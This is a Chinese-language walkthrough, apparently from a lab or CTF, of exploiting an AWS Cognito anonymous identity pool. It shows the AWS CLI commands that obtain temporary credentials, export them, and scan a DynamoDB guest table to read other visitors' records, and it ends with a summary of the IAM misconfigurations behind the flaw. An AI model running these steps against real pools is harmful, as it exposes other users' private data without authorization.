# Cognito 匿名身份 + DynamoDB 越权

攻击链：S3 静态网站，前端 JS 使用 Cognito Identity Pool 匿名换取 STS 临时凭证，直接访问 DynamoDB，权限过大导致可全表扫描、读取其他访客数据。



## 流程总览

1. 调用 `cognito-identity get-id`，匿名获取 Cognito IdentityId

2. 调用 `cognito-identity get-credentials-for-identity`，用 IdentityId 换取 STS 临时凭证
3. 将临时凭证配置到当前 shell 环境变量
4. 使用该凭证执行 `dynamodb scan` 获取全部表数据
5. 使用 `dynamodb get-item` 根据拿到的 `guest_id` 精准读取单条访客记录

> 前提：Identity Pool 开启 `AllowUnauthenticatedIdentities`，匿名角色允许 `dynamodb:Scan`、`dynamodb:GetItem`



### 1. 获取匿名 IdentityId

```
aws cognito-identity get-id \
--identity-pool-id "us-east-1:836c17334724-485b-b532-52d5ca7bb688" \
--region us-east-1
```

输出

```
{
    "IdentityId": "us-east-1:4d571309-b075-ce8c-3c1e-7a756aa698c8"
}
```



### 2. 用 IdentityId 获取 STS 临时凭证

```
aws cognito-identity get-credentials-for-identity \
--identity-id "us-east-1:4d571309-b075-ce8c-3c1e-7a756aa698c8" \
--region us-east-1
```

![](images/ffb922189d0cacd54247720ed37c6b07582e6ef5.png)

输出包含 `AccessKeyId`、`SecretKey`、`SessionToken`、`Expiration`。



### 3. 导入凭证到 shell 环境变量

替换成你拿到的值：

```
export AWS_ACCESS_KEY_ID="ASIAU2VYTBGYMD57RZZI"
export AWS_SECRET_ACCESS_KEY="H4ekzZvL/DDbK6gj7cMdzEi1IIv4cgu7BlAL1cH6"
export AWS_SESSION_TOKEN="IQoJb3JpZ2luX2VjEA8aCXVzLWVhc3QtMSJHMEUC..."
export AWS_DEFAULT_REGION="us-east-1"
```



### 4. DynamoDB Scan 全表扫描（风险点）

```
aws dynamodb scan \
--table-name "complimentary-GuestWellnessProfiles"
```



### 5. DynamoDB GetItem 精准查询指定访客

拿到 `guest_id`（例：`guest-vibe`）后构造：

```
aws dynamodb get-item \
--table-name "complimentary-GuestWellnessProfiles" \
--key '{"guest_id":{"S":"guest-vibe"}}'
```



## 前端 JS 对应逻辑摘要（app.js）

```
// 1. 配置身份池
AWS.config.credentials = new AWS.CognitoIdentityCredentials({
  IdentityPoolId: "us-east-1:836c17334724-485b-b532-52d5ca7bb688"
});

// 2. 获取匿名身份、换取凭证
AWS.config.credentials.get(function(err){
  if(!err){
    // 3. 使用凭证初始化 DynamoDB 客户端
    const dynamodb = new AWS.DynamoDB({region:"us-east-1"});
    dynamodb.getItem({
      TableName: "complimentary-GuestWellnessProfiles",
      Key: { guest_id: { S: guestId() } }
    }, callback);
  }
})
```



## 安全问题总结

  1.信任前端本地生成的 `guestId()` 做数据隔离，完全无效；

2. 匿名 IAM 角色权限过大，开放 `Scan`；
3. IAM 策略没有添加条件限制（没有绑定 `cognito-identity.amazonaws.com:sub`），匿名身份可以读取任意 `guest_id` 的数据；
4. 敏感信息（密码、邮箱）直接保存在 DynamoDB 中。
